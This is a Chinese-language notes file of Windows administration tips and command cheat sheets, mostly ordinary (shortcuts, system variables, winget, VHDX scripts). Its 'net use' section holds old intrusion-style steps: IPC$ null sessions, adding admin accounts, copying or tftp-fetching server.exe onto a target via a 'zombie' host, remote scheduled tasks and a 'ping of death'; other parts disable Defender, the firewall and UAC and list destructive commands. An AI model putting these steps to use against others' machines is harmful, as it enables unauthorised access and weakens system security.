# 操作系统笔记
---
## win12/11跳过网络激活

联网界面按下 Shift+F10 快捷键，命令提示符页面输入：oobe\bypassnro.cmd，重启后，在联网界面选择“我没有Internet连接”选项，即可跳过联网激活。

第一种：同时按下Alt+f4 或者同时按下Fn+Alt+f4(基本能解决问题)。  
第二种：同时按下Shift+F10或者同时按下Fn+Shift+F10调出命令提示符窗口，输入：taskkill /F /IM oobenetworkconnectionflow.exe，回车执行，即可结束联网进程。  
第三种：同时按下Shift+F10或者同时按下Fn+Shift+F10调出命令提示符窗口，输入：taskmgr 命令，调出，任务管理器找到Network Connection Flow进程，右击结束进程即可。 


## 永久关闭实时保护
cmd下输入gpedit.msc，计算机配置>管理模板>windows组件>microsoft defender>关闭windows defender>已启用

## 启用administrator帐号：
接着在终端界面输入“ net user administrator /active:yes ”按下回车。最后重启就可以完成启用了。
1. 按 shift+F10 打开 cmd
2. 输入 lusrmgr.msc 将 administrator 启用
3. 关闭 lusrmgr.msc 回到 cmd
4. 输入 taskmgr.exe 打开任务管理器
5. 结束进程 msoobe


## windows系统激活：
运行命令提示符（管理员），输入：slmgr /ipk <新密钥> slmgr /ato 或重置激活状态：slmgr /rearm
```
winver-------查看系统内核版本,以及注册用户信息:
slmgr.vbs -xpr-------查询系统是否永久激活:
slmgr.vbs -dli-------查询系统版本、部分产品密钥、许可证状态:
slmgr.vbs -dlv-------查询系统软件授权服务:
```

## Windows10/11局域网共享的“免密访问”

一键注册表修复方案
你可以将以下代码保存为 .reg 文件双击运行，或者手动在注册表中修改。
方法一：使用 .reg 文件（推荐，最快）
在桌面新建一个文本文档，命名为 fix_share.reg。
将以下内容复制进去并保存：
```
Windows Registry Editor Version 5.00
[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters]
"AllowInsecureGuestAuth"=dword:00000001

```
双击运行该文件，点击“是”确认导入。
‌无需重启‌，立即尝试从另一台电脑访问 \\你的IP地址。

## 强制开启远程桌面服务

终极注册表修复, 如果以上步骤都无效，检查系统是否通过组策略禁用了RDP：打开注册表编辑器，定位到：HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server。找到fDenyTSConnections键值，将其数值改为‌0‌，重启电脑后即可强制启用远程桌面。

## WIN组合键快速操作
```
‌Win + Shift + S‌：唤起高级截图工具，支持矩形、任意形状、窗口截图，截图后直接存入剪贴板，无需保存文件即可粘贴。
‌Win + V‌：打开‌剪贴板历史记录‌。开启后，你可以粘贴之前复制过的多条文本或图片，而不仅仅是最新的一条。
‌Win + . (句号)‌：打开表情符号和特殊字符面板，快速输入 emoji、颜文字或生僻符号。
‌Win + Ctrl + D‌：新建一个虚拟桌面。适合将工作、游戏、学习场景完全隔离，互不干扰。
‌Win + Tab‌：打开任务视图，查看所有虚拟桌面和当前打开的所有窗口缩略图。
‌Ctrl + Shift + Esc‌：直接打开任务管理器。比传统的 Ctrl+Alt+Del 快一步，卡顿时无需等待中间菜单。
```
## 📌 实用Shell快捷命令
这类命令直接在资源管理器地址栏或运行窗口输入，一键直达系统隐藏位置：
```
shell:startup：打开开机自启文件夹，把应用快捷方式拖进去即可实现开机自动启动。
shell:Common Startup	打开‌所有用户‌的开机自启文件夹（比普通 startup 权限更高）
‌shell:desktop‌：直接定位到桌面文件夹，快速查看所有桌面文件的实际存储路径。
‌shell:downloads‌：一键打开系统默认下载文件夹，无需手动导航。
shell:AppData	打开当前用户的 AppData\Roaming 文件夹（软件配置常存于此）
shell:Local AppData	打开 AppData\Local 文件夹（缓存、临时数据常存于此）
shell:SendTo	打开“发送到”菜单文件夹，可自定义右键“发送到”选项
shell:PrintersFolder	直接打开设备和打印机面板
```
## Windows 运维常用命令大全（精简无重复版）
所有命令保留原有分类与条目数量，说明大幅精简，核心功能一目了然：
```



一、系统管理与维护类

whoami：显示当前用户
cmd.exe--------CMD命令提示符
runas /user:admin cmd：管理员启动CMD
start notepad：启动应用程序
sysdm.cpl：打开系统属性
appwiz.cpl：程序卸载面板
control：进入控制面板
dcomcnfg：系统组件服务配置
dxdiag：查看DirectX信息
msinfo32：系统全量信息
systeminfo：CMD下查系统信息
msconfig：启动项配置
gpedit.msc：本地组策略
secpol.msc：本地安全策略
regedit.exe：打开注册表
regedt32：高权限注册表编辑器
compmgmt.msc：计算机综合管理
devmgmt.msc：设备管理器
diskmgmt.msc：磁盘分区管理
services.msc：系统服务管理
eventvwr：系统事件查看器
sfc /scannow：修复损坏系统文件
cleanmgr：磁盘清理
defrag C: /O：机械硬盘碎片优化
winver：查看Windows版本
ver：CMD下查系统版本
hostname：显示计算机名
time：设置/查看系统时间
date：设置/查看系统日期
slmgr.vbs -xpr：查询系统激活状态
wmic qfe list：列出已装系统补丁
wmic bios get serialnumber：读取BIOS序列号
powercfg /energy：生成电源诊断报告
lusrmgr.msc：本地用户组管理
netplwiz：用户账户配置
mmc：自定义管理控制台
ntbackup：系统备份还原
perfmon.msc：系统性能监测
progman：经典程序管理器
rsop.msc：组策略结果校验
sfc.exe：系统文件检查器
sigverif：校验文件数字签名
sysedit：经典系统配置编辑器
syskey：系统核心加密
utilman：辅助工具管理器
winchat：XP局域网聊天
winmsd：老式系统信息工具
wmimgmt.msc：WMI配置面板
wscript：脚本宿主设置
wupdmgr：启动系统更新
taskschd.msc：任务计划程序
fsmgmt.msc-----共享文件夹管理器

二、进程与会话管理类

taskkill /f /im explorer.exe & start explorer.exe：重启资源管理器
taskmgr：打开任务管理器
tasklist：列出运行中进程
tasklist /svc：查看进程关联服务
taskkill /f /im chrome.exe：按名强制结束进程
taskkill /PID 1234 /T：按PID结束进程树
taskkill /im notepad.exe：结束指定进程
start [程序名]：启动指定程序
net start：查看运行中服务
net start [服务名]：启动指定服务
net stop [服务名]：停止指定服务
sc query：查询服务状态
sc stop WinDefend：停止指定服务
sc config DiagTrack start= disabled：禁用指定服务
wmic process get name,processid：导出进程列表
query session：查看远程桌面会话
qwinsta：显示终端服务会话（同query session）
logoff：注销当前账户
shutdown /s：执行关机
shutdown /r：执行重启
shutdown /l：执行注销
shutdown /h /f：强制休眠
shutdown /a：取消定时关机
shutdown /s /t 3600：定时3600秒后关机
shutdown /r /t 0：立即重启
shutdown /s /t 0：立即关机
rononce -p：15秒后自动关机
tsshutdn：60秒倒计时关机

三、网络诊断与配置类

nslookup www.qq.com：DNS解析查询
netstat -an：查看所有网络连接
netstat -ano | findstr :3389：校验3389端口状态
ipconfig /all：查看完整网络配置
ipconfig /flushdns：清除DNS缓存
ipconfig /registerdns：重新注册DNS
getmac：查看网卡MAC地址
getmac /v：查看MAC地址详情
ncpa.cpl：本地连接面板
firewall.cpl：防火墙设置
net share：查看本地共享
net user Tech /delete：删除用户
net user Tech P@ssw0rd /add：创建用户
net user administrator 123456>nul：修改用户密码
net user administrator * ：清空密码
net localgroup administrators Tech /add：提权为管理员
net view [IP地址]：查看远程主机共享
net use h: \\IP\ipc$ "密码" /user:"用户名"：映射远程磁盘
net use h: \\192.168.0.2\c$ "123456" /user:"administrator"c$：例
net use ipipc$ /del：删除IPC链接
net use h: /del：删除网络映射盘
ftp：启动FTP客户端
ftp://用户名:密码@地址:端口/：FTP资源访问格式
tracert [ip/域名]：路由追踪
tracert www.baidu.com：路由追踪
ping 8.8.8.8 -t：持续测试网络连通
arp -a：查看ARP缓存表
netsh interface ip show config：查看网卡配置
netsh interface ip set dns "以太网" static 8.8.8.8：设置静态DNS
netsh winsock reset：重置网络协议栈
netsh advfirewall set allprofiles state off：临时关闭防火墙
route print：查看系统路由表
net use K: \\192.168.1.100\share：映射网络驱动器
netsh wlan show profiles：查看保存的WiFi列表
netsh wlan show profile name="Home" key=clear：查看WiFi明文密码
netsh wlan connect ssid="Office"：连接指定WiFi
pathping www.taobao.com：路由丢包综合测试
telnet：启动Telnet客户端
netsh trace start capture=yes：启动网络抓包
netsh trace stop：停止网络抓包
for /l %d in (1,1,255) do ping 192.168.1.%d：批量Ping扫描网段
for /L %i in (1,1,100) do ping -n 1 192.168.1.%i：批量Ping扫描

四、文件与磁盘操作类

chkdsk z:/f：修复磁盘错误
chkdsk /f：检查磁盘错误并修复（需重启） [管理员]
dfrg.msc：图形化磁盘碎片整理
format 盘符 /FS：类型 格式化磁盘，类型：FAT、FAT32、NTFS,例：Format D: /FS:NTFS
dir /s /ah：显示所有隐藏文件
cd /d D:\logs：跨盘符切换目录
robocopy C:\src D:\backup /MIR /MT:8：多线程镜像备份
del /F /Q *.tmp：强制删除临时文件
rd /S /Q "D:\old"：无提示删除非空目录
fsutil file createnew test.txt 1048576：生成1MB测试文件
type filename.txt：查看文本文件内容
copy file1.txt+file2.txt merged.txt：合并多个文件
xcopy C:\data D:\backup /E /H /C：完整复制目录树
move file.txt D:\newfolder：移动指定文件
ren old.txt new.txt：重命名文件
attrib +h secret.txt：设置文件隐藏属性
fc file1.txt file2.txt：对比文件内容差异
find "error" log.txt：搜索文件指定字符串
tree /F：显示完整目录树
md newfolder：创建新目录
cipher /W:D:：擦除磁盘剩余空间
compact /c /s：启用NTFS压缩
diskpart：命令行磁盘分区工具
format E: /FS:NTFS /Q：快速格式化磁盘

五、快捷工具与运维实战类

snippingtool：系统截屏工具
notepad：打开记事本
osk：打开屏幕键盘
mspaint：打开画图板
magnify：系统放大镜
wiaacmgr：扫描仪向导
write：打开写字板
mobsync：文件同步命令
syncapp：创建系统公文包
shrpubw：共享文件夹创建向导
Sndvol32：音量控制程序
tourstart：XP系统漫游引导
eudcedit：系统造字程序
explorer：打开资源管理器
packager：OLE对象包装程序
regsvr32 /u *.dll：反注册指定DLL
regsvr32 /u zipfldr.dll：取消ZIP挂载支持
certmgr.msc：数字证书管理
calc：启动计算器
charmap：字符映射表
cliconfg：SQL客户端网络配置
Clipbrd：剪贴板查看器
conf：启动Netmeeting
ciadv.msc：索引服务配置
odbcad32：ODBC数据源管理
oobe/msoobe /a：校验XP系统激活
iexpress：系统自带安装包封装工具
ntmsmgr.msc：移动存储管理器
ntmsoprq.msc：移动存储操作请求
drwtsn32：系统崩溃日志抓取
dvdplay：系统DVD播放器
mplayer2：简易媒体播放器
mem.exe：老式内存查看工具
net start messenger：启动信使服务
net stop messenger：停止信使服务
sndrec32：系统录音机
mstsc：远程桌面连接
narrator：屏幕“讲述人”
forfiles /p "C:\logs" /s /m *.log /d -7 /c "cmd /c del @path"：自动清理过期日志
auditpol /set /category:"Account Logon" /success:enable：启用登录审核
wmic product get name,version > software.csv：导出软件清单
wmic memorychip get capacity,speed：读取内存硬件信息
wmic diskdrive get model,size：读取硬盘硬件信息
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Run"：查看开机启动项
schtasks /query /fo LIST /v：导出计划任务详情
vssadmin list shadows：查看卷影副本
powercfg /batteryreport：生成电池健康报告
ddeshare：DDE共享配置
set path=%path%;"c:\@"：追加环境变量路径
set path="c:\@"：覆盖环境变量路径
net config server /srvcomment:"新计算机名"：修改计算机名
virtmgmt.msc--------hyper-v虚拟机

```
高危操作预警 ⚠️
```
:: 永久删除命令（不可恢复）
format C: /FS:NTFS
diskpart → clean

:: 谨慎使用的命令
del /F /S /Q *.*
rd /S /Q C:\Windows
```

## net use操作详解
```
net use ipipc$ " " /user:" " 建立IPC空链接
net use ipipc$ "密码" /user:"用户名" 建立IPC非空链接
net use h: ipc$ "密码" /user:"用户名" 直接登陆后映射对方C：到本地为H:
net use h: ipc$ 登陆后映射对方C：到本地为H:
net use ipipc$ /del 删除IPC链接
net use h: /del 删除映射对方到本地的为H：的映射
net user 用户名　密码　/add 建立用户
net user guest /active:yes 激活guest用户
net user 查看有哪些用户
net user 帐户名 查看帐户的属性
net localgroup administrators 用户名 /add 把“用户”添加到管理员中使其具有管理员权限
net start 查看开启了哪些服务
net start 服务名　开启服务；（如：net start telnet， net start schedule)
net stop 服务名 停止某服务
net time 目标ip 查看对方时间
net time 目标ip /set 设置本地计算机时间与“目标IP”主机的时间同步，加上参数/yes可取消确认信息
net view 查看本地局域网内开启了哪些共享
net view ip 查看对方局域网内开启了哪些共享
net config 显示系统网络设置
net logoff 断开连接的共享
net pause 服务名 暂停某服务
net send ip "文本信息" 向对方发信息
net ver 局域网内正在使用的网络连接类型和信息
net share 查看本地开启的共享
net share ipc$ 开启ipc$共享
net share ipc$ /del 删除ipc$共享
net share c$ /del 删除C：共享
net user guest 12345 用guest用户登陆后用将密码改为12345
net password 密码 更改系统登陆密码
netstat -a 查看开启了哪些端口，常用netstat -an
netstat -n 查看端口的网络连接情况，常用netstat -an
netstat -v 查看正在进行的工作
netstat -p 协议名 例：netstat -p tcq/ip 查看某协议使用情况
netstat -s 查看正在使用的所有协议使用情况
nbtstat -A ip 对方136到139其中一个端口开了的话，就可查看对方最近登陆的用户名
tracert -参数 ip(或计算机名） 跟踪路由（数据包），参数：“-w数字”用于设置超时间隔。
ping ip（或域名） 向对方主机发送默认大小为32字节的数据，参数：“-l[空格]数据包大小”；“-n发送数据次数”；“-t”指一直ping。
ping -t -l 65500 ip 死亡之ping（发送大于64K的文件并一直ping就成了死亡之ping)
ipconfig (winipcfg) 用于windows NT及XP(windows 95 98）查看本地ip地址，ipconfig可用参数“/all”显示全部配置信息
tlist -t 以树行列表显示进程（为系统的附加工具，默认是没有安装的，在安装目录的Support/tools文件夹内）
kill -F 进程名 加-F参数后强制结束某进程（为系统的附加工具，默认是没有安装的，在安装目录的Support/tools文件夹内）
del -F 文件名 加-F参数后就可删除只读文件,/AR、/AH、/AS、/AA分别表示删除只读、隐藏、系统、存档文件，/A-R、/A-H、/A-S、/A-A表示删除除只读、隐藏、系统、存档以外的文件。例如“DEL/AR *.*”表示删除当前目录下所有只读文件，“DEL/A-S *.*”表示删除当前目录下除系统文件以外的所有文件
del /S /Q 目录 或用：rmdir /s /Q 目录 /S删除目录及目录下的所有子目录和文件。同时使用参数/Q 可取消删除操作时的系统确认就直接删除。（二个命令作用相同）
move 盘符路径要移动的文件名　存放移动文件的路径移动后文件名 移动文件，用参数/y将取消确认移动目录存在相同文件的提示就直接覆盖
fc one.txt two.txt > 3st.txt 对比二个文件并把不同之处输出到3st.txt文件中，"> "和"> >" 是重定向命令
at id号 开启已注册的某个计划任务
at /delete 停止所有计划任务，用参数/yes则不需要确认就直接停止
at id号 /delete 停止某个已注册的计划任务
at 查看所有的计划任务
at ip time 程序名（或一个命令） /r 在某时间运行对方某程序并重新启动计算机
finger username @host 查看最近有哪些用户登陆
telnet ip 端口 远程登陆服务器，默认端口为23
open ip 连接到IP（属telnet登陆后的命令）
telnet 在本机上直接键入telnet 将进入本机的telnet
copy 路径文件名1　路径文件名2 /y 复制文件1到指定的目录为文件2，用参数/y就同时取消确认你要改写一份现存目录文件
copy c:srv.exe ipadmin$ 复制本地c:srv.exe到对方的admin下
copy 1st.jpg/b+2st.txt/a 3st.jpg 将2st.txt的内容藏身到1st.jpg中生成3st.jpg新的文件，注：2st.txt文件头要空三排，参数：/b指二进制文件，/a指ASCLL格式文件
copy ipadmin$svv.exe c: 或：copyipadmin$*.* 复制对方admini$共享下的srv.exe文件（所有文件）至本地C：
xcopy 要复制的文件或目录树　目标地址目录名 复制文件和目录树，用参数/Y将不提示覆盖相同文件
用参数/e才可连目录下的子目录一起复制到目标地址下。
tftp -i 自己IP（用肉机作跳板时这用肉机IP) get server.exec:server.exe 登陆后，将“IP”的server.exe下载到目标主机c:server.exe 参数：-i指以二进制模式传送，如传送exe文件时用，如不加-i 则以ASCII模式（传送文本文件模式）进行传送
tftp -i 对方IP　put c:server.exe 登陆后，上传本地c:server.exe至主机
ftp ip 端口 用于上传文件至服务器或进行文件操作，默认端口为21。bin指用二进制方式传送（可执行文件进）；默认为ASCII格式传送（文本文件时）
route print 显示出IP路由，将主要显示网络地址Network addres，子网掩码Netmask，网关地址Gateway addres，接口地址Interface
arp 查看和处理ARP缓存，ARP是名字解析的意思，负责把一个IP解析成一个物理性的MAC地址。arp -a将显示出全部信息
start 程序名或命令 /max 或/min 新开一个新窗口并最大化（最小化）运行某程序或命令
mem 查看cpu使用情况
attrib 文件名（目录名） 查看某文件（目录）的属性
attrib 文件名 -A -R -S -H 或 +A +R +S +H 去掉（添加）某文件的 存档，只读，系统，隐藏 属性；用+则是添加为某属性
dir 查看文件，参数：/Q显示文件及目录属系统哪个用户，/T:C显示文件创建时间，/T:A显示文件上次被访问时间，/T:W上次被修改时间
date /t 、 time /t 使用此参数即“DATE/T”、“TIME/T”将只显示当前日期和时间，而不必输入新日期和时间
set 指定环境变量名称=要指派给变量的字符 设置环境变量
set 显示当前所有的环境变量
set p（或其它字符） 显示出当前以字符p（或其它字符）开头的所有环境变量
pause 暂停批处理程序，并显示出：请按任意键继续....
if 在批处理程序中执行条件处理（更多说明见if命令及变量）
goto 标签 将cmd.exe导向到批处理程序中带标签的行（标签必须单独一行，且以冒号打头，例如：“：start”标签）
call 路径批处理文件名 从批处理程序中调用另一个批处理程序 （更多说明见call /?）
for 对一组文件中的每一个文件执行某个特定命令（更多说明见for命令及变量）
echo on或off 打开或关闭echo，仅用echo不加参数则显示当前echo设置
echo 信息 在屏幕上显示出信息
echo 信息 >> pass.txt 将"信息"保存到pass.txt文件中
findstr "Hello" aa.txt 在aa.txt文件中寻找字符串hello
find 文件名 查找某文件
title 标题名字 更改CMD窗口标题名字
color 颜色值 设置cmd控制台前景和背景颜色；0=黑、1=蓝、2=绿、3=浅绿、4=红、5=紫、6=黄、7=白、8=灰、9=淡蓝、A=淡绿、B=淡浅绿、C=淡红、D=淡紫、E=淡黄、F=亮白
prompt 名称 更改cmd.exe的显示的命令提示符（把C：、D：统一改为：EntSky )
ver 在DOS窗口下显示版本信息
winver 弹出一个窗口显示版本信息（内存大小、系统版本、补丁版本、计算机名）
format 盘符 /FS：类型 格式化磁盘，类型：FAT、FAT32、NTFS,例：Format D: /FS:NTFS
md　目录名 创建目录
replace 源文件　要替换文件的目录 替换文件
ren 原文件名　新文件名 重命名文件名
tree 以树形结构显示出目录，用参数-f 将列出第个文件夹中文件名称
type 文件名 显示文本文件的内容
more 文件名 逐屏显示输出文件
doskey 要锁定的命令=字符
doskey 要解锁命令= 为DOS提供的锁定命令（编辑命令行，重新调用win2k命令，并创建宏）。如：锁定dir命令：doskey dir=entsky （不能用doskey dir=dir）；解锁：doskey dir=
taskmgr 调出任务管理器
chkdsk /F D: 检查磁盘D并显示状态报告；加参数/f并修复磁盘上的错误
tlntadmn telnt服务admn，键入tlntadmn选择3，再选择8，就可以更改telnet服务默认端口23为其它任何端口
exit 退出cmd.exe程序，用参数/B则是退出当前批处理脚本而不是cmd.exe
path 路径可执行文件的文件名 为可执行文件设置一个路径。
cmd 启动一个win2K命令解释窗口。参数：/eff、/en 关闭、开启命令扩展；更我详细说明见cmd /?
regedit /s 注册表文件名 导入注册表；参数/S指安静模式导入，无任何提示；
regedit /e 注册表文件名 导出注册表
cacls 文件名　参数 显示或修改文件访问控制列表（ACL）——针对NTFS格式时。参数：/D 用户名：设定拒绝某用户访问；/P 用户名：perm 替换指定用户的访问权限；/G 用户名：perm 赋予指定用户访问权限；Perm 可以是： N 无，R 读取， W 写入， C 更改（写入），F 完全控制；例：cacls D: est.txt /D pub 设定d: est.txt拒绝pub用户访问。
cacls 文件名 查看文件的访问用户权限列表
REM 文本内容 在批处理文件中添加注解
netsh 查看或更改本地网络配置情况
IIS服务命令
iisreset /reboot 重启win2k计算机（但有提示系统将重启信息出现）
iisreset /start或stop 启动（停止）所有Internet服务
iisreset /restart 停止然后重新启动所有Internet服务
iisreset /status 显示所有Internet服务状态
iisreset /enable或disable 在本地系统上启用（禁用）Internet服务的重新启动
iisreset /rebootonerror 当启动、停止或重新启动Internet服务时，若发生错误将重新开机
iisreset /noforce 若无法停止Internet服务，将不会强制终止Internet服务
iisreset /timeout Val在到达逾时间（秒）时，仍未停止Internet服务，若指定/rebootonerror参数，则电脑将会重新开机。预设值为重新启动20秒，停止60秒，重新开机0秒。

```

## 常用系统变量：

1 简介
“%windir%”就是指windows系统文件的安装目录，
“%”是 系统变量的一种表示方法 ，在系统升级补丁和病毒添加内容进 系统文件夹时都需这么编写程式，以便于准确的把东西加到目的位置。
例如，你的操作系统是XP（系统目录是windows），装在c盘，当前登录的用户名为Administrator的话，那么：

2 具体介绍
```
当前系统盘符
%systemdrive%或%HomeDrive% = C:\
当前系统目录
%systemroot%或%Windir%=C:\WINDOWS
当前用户配置文件文件夹
%UserProfile%或%HOMEPATH%=c:\user\administrator\或C:\Documents and Settings\Administrator\
所有用户配置文件文件夹
%AllUsersProfile%=C:\ProgramData或C:\Documents and Settings\All Users\
临时文件夹之一 当前用户Temp缓存
%temp% = %USERPROFILE%\Local Settings\Temp =C:\Users\admin\AppData\Local\Temp或C:\Documents and Settings\Administrator\Local Settings\Temp\
临时文件夹之二 系统Temp缓存
%SystemRoot%\TEMP\=C:\WINDOWS\Temp\
程序文件夹
%ProgramFiles%=C:\Program Files\
包含用户帐户的域的名称
%USERDOMAIN%
当前登录的用户的名称
%USERNAME%=Administrator
用户桌面
%USERPROFILE%\Desktop=C:\Users\admin\Desktop\或C:\Documents and Settings\Administrator\桌面
本地默认情况下应用程序存储数据的位置
%APPDATA%=C:\Documents and Settings\Administrator\Application Data
显示当前目录---批处理显示当前目录
%CD%=C:\Documents and Settings\Administrator
启动当前的 Cmd.exe 的准确命令行
%CMDCMDLINE%
当前的“命令处理程序扩展”的版本号
%CMDEXTVERSION%
计算机的名称
%COMPUTERNAME%
命令行解释器可执行程序的准确路径
%COMSPEC%
当前日期
%DATE%
当前时间（精确到毫秒）
%TIME%
上一条命令的错误代码
%ERRORLEVEL%
验证当前登录会话的域控制器的名称
%LOGONSERVER%
安装在计算机上的处理器的数目
%NUMBER_OF_PROCESSORS%
操作系统名称
%OS%
3 其他
指定可执行文件的搜索路径
%PATH%
操作系统认为可执行的文件扩展名的列表
%PATHEXT%
处理器的芯片体系结构
%PROCESSOR_ARCHITECTURE%
处理器说明
%PROCESSOR_IDENTIFIER%
计算机上安装的处理器的型号
%PROCESSOR_LEVEL%
处理器的版本号
%PROCESSOR_REVISION%
当前解释程序的命令提示符设置
%PROMPT%
0 到 32767 之间的任意十进制数字（随机数）
%RANDOM%
```
以上面的假设，%windir%实际就是C:\windows
如果对%%括起来的 系统变量不清楚，
可点击开始按钮，打开运行--输入cmd--在dos 命令提示符窗口下输入:echo %windir% 即可得到答案.



## winget的使用方法
```
搜索软件：winget search <应用名>，查找可用软件包并获取ID。
安装软件：winget install <应用ID>，一条命令静默安装，省去“下一步”流程。
升级软件：winget upgrade --all，一键更新所有可升级软件。
卸载软件：winget uninstall <应用ID>，干净移除程序。
查看已装软件：winget list，列出系统已安装的包。
导出/导入‌：winget export和winget import，备份软件列表，迁移新电脑时批量还原环境。‌‌
```

## 查看Vulkan 的安装状态
vulkaninfo 是 Vulkan 官方提供的一个命令行工具‌，用于检查系统上 Vulkan 的安装状态、驱动支持、GPU 设备和扩展信息


## 运行框运行记录关闭

通过 Windows 设置关闭（推荐方法）  
这是最简单且无需修改注册表的方法，适用于 Windows 10 和 Windows 11。
按下 Win + I 快捷键打开设置,点击隐私和安全性,在左侧菜单中选择常规,找到选项“允许 Windows 跟踪应用启动，以改进“开始”和搜索结果”
将该开关关闭,关闭此开关后，系统将不再记录你在“运行”对话框中输入的任何命令，历史记录将被清空且不再生成
通过注册表关闭
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced
在右侧窗格中找到名为 Start_TrackProgs 的DWORD值，双击 Start_TrackProgs，将其数值数据从 1（启用）改为 0（禁用），点击 确定，更改会立即生效，无需重启

## 清除Windows运行框（Win+R）历史记录

删除注册表RunMRU项下的值, 计算机\HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU


## 通过注册表禁用搜索历史记录（所有版本适用）

按下 Win + R，输入 regedit，按回车。
导航至路径：HKEY_CURRENT_USER\Software\Policies\Microsoft\Windows\Explorer。
若无 Explorer 项，右键点击 Windows > 新建 > 项，命名为 Explorer。
在 Explorer 项右侧空白处右键 > 新建 > DWORD (32位) 值，命名为 DisableSearchBoxSuggestions。
双击该值，将数值数据设为 1，点击确定
重启资源管理器或重启电脑生效


## 清除资源管理器搜索历史记录

定位到注册表目示，删除所有历史记录

HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\WordWheelQuery

## wintogo取消屏蔽本地磁盘

1.进入WTG系统，Win+R 输入regedit 打开注册表编辑器
计算机\HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Services\partmgr\Parameters
2.把SanPolicy项值改成1，默认屏蔽状态下值是4

## Win11启动文件夹全解析
```
【启动文件夹的路径与访问方式】
启动文件夹分系统级与用户级：  
系统级路径为`C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup`（公共启动）  
用户级路径为`C:\Users\用户名\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`（需替换实际用户名）。  
访问方式有两种：通过运行对话框（`Win+R`输入`shell:common startup`或`shell:startup`）；或直接导航（粘贴对应路径至“此电脑”地址栏回车）。  
【添加启动项的实用方法】
三种添加方式：快捷方式复制法（创建程序/文件/文件夹的快捷方式，复制至目标启动文件夹）；注册表编辑法（用户级路径`HKEY_CURRENT_USER\...\Run`，系统级`HKEY_LOCAL_MACHINE\...\Run`，新建字符串值填写程序完整路径）；批处理文件法（新建记事本输入多行`start "" "路径"`命令，保存为`.bat`文件，编码选ANSI）。
```
## 让运行框默认为管理员模式运行

windows运行框默认为使用管理权限创建此任务（让cmd默认为管理员模式）
步骤：打开运行窗口（WIN+R）输入：gpedit.msc或secpol.msc
依次选择：计算机配置-->windows设置 -->安全设置-->本地策略 -->  安全选项 :将”用户帐户控制：以管理员批准模式运行所有管理员“设置为”已禁止“

## VHD命令操作
创建名为 create_vhdx.bat 的批处理文件，以管理员身份运行。该脚本将创建一个 20GB 的动态扩展 VHDX 文件，挂载并格式化为 NTFS。

```batch

@echo off
:: 检查管理员权限
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo 请以管理员身份运行此脚本
    pause
    exit /b
)

:: 配置参数
set "VHDX_PATH=D:\MyVirtualDisk.vhdx"
set "MAX_SIZE_MB=20480"
set "DRIVE_LETTER=V"

:: 生成 DiskPart 脚本
(
    echo create vdisk file="%VHDX_PATH%" maximum=%MAX_SIZE_MB% type=expandable
    echo select vdisk file="%VHDX_PATH%"
    echo attach vdisk
    echo convert gpt
    echo create partition primary
    echo format fs=ntfs quick label="VHDX_Data"
    echo assign letter=%DRIVE_LETTER%
    echo exit
) > "%temp%\vhdx_script.txt"

:: 执行 DiskPart
diskpart /s "%temp%\vhdx_script.txt"

:: 清理临时文件
del "%temp%\vhdx_script.txt"

echo VHDX 创建并挂载完成，盘符: %DRIVE_LETTER%:
pause
```
‌关键说明：‌

type=expandable：动态扩展，节省物理空间；若需高性能改为 type=fixed。
maximum：单位为 MB，示例中 20480 即 20GB。
convert gpt：现代系统推荐 GPT 分区表，若需兼容旧 BIOS/MBR 可改为 convert mbr。
请确保 D: 盘有足够空间，且 V: 盘符未被占用。
这个脚本能帮你快速创建VHDX，不过还有一些细节可以看看，比如如何将VHDX转为固定大小或者创建后如何删除V盘

## 用 DISKPART 批处理创建 VHDX 的核心思路

是：先用 create vdisk 建盘，再 attach vdisk 挂载，接着分区格式化，最后可选地做引导配置‌。下面给你可直接套用的脚本和关键参数说明。

📜 完整批处理脚本

把下面内容存成 .bat 文件，右键“以管理员身份运行”即可：

```batch

@echo off
echo === 开始创建 VHDX 虚拟磁盘 ===

:: 进入 diskpart 交互环境
diskpart /s "%~dp0create_vhdx.txt"

echo === VHDX 创建完成 ===
pause

```

然后在同目录下建一个 create_vhdx.txt，写入以下命令：

```diskpart

:: 1. 创建 40GB 动态扩展 VHDX（路径和大小按需修改动态和固定expandable/fixed）
create vdisk file="D:\Win11_Test.vhdx" maximum=40960 type=expandable

:: 2. 选中并挂载
select vdisk file="D:\Win11_Test.vhdx"
attach vdisk

:: 3. 初始化磁盘（UEFI 用 GPT，BIOS 用 MBR）
select disk 1
clean
convert gpt

:: 4. 创建主分区并格式化
create partition primary
format fs=ntfs quick label="VHDX_System"
assign letter=V

:: 5. 退出
exit

```
⚠️ select disk 1 里的编号是假设新挂载的虚拟磁盘是“磁盘 1”，实际编号用 list disk 确认，‌千万别选错物理磁盘‌，否则 clean 会清空数据。‌‌

🔧 关键参数说明
‌maximum‌：单位是 MB，40GB 就写 40960。做系统盘建议至少 60GB 以上。
‌type=fixed‌：固定大小，创建即占满空间，性能更稳，适合系统盘；‌type=expandable‌ 是动态扩展，按需增长，省空间，适合数据盘。
‌convert gpt‌：UEFI 启动的机器必须用 GPT；老式 BIOS 用 convert mbr。‌‌

‌
🚀 部署系统到 VHDX（可选）
若要把 Windows 装进 VHDX，挂载后还需用 DISM 把镜像写进去：‌‌

‌

```batch

:: 挂载 ISO 后找到 install.wim，假设 ISO 挂载为 E 盘
dism /apply-image /imagefile:"E:\sources\install.wim" /index:1 /applydir:V:\

```
然后添加启动项：‌‌

```batch

:: UEFI 机器（S 为系统分区盘符）
bcdboot V:\windows /s S: /f UEFI

:: BIOS 机器
bcdboot V:\windows /s S: /f BIOS

```
💡 小提示
整个流程‌必须以管理员身份‌运行 CMD 或 PowerShell，否则 diskpart 会报权限不足。
想省事的话，直接用 PowerShell 也行，一条命令搞定创建：‌‌

```powershell

New-VHD -Path "D:\Win11_Test.vhdx" -SizeBytes 40GB -Dynamic
Mount-VHD -Path "D:\Win11_Test.vhdx"

```
用完记得 detach vdisk 卸载，避免文件被占用。‌‌

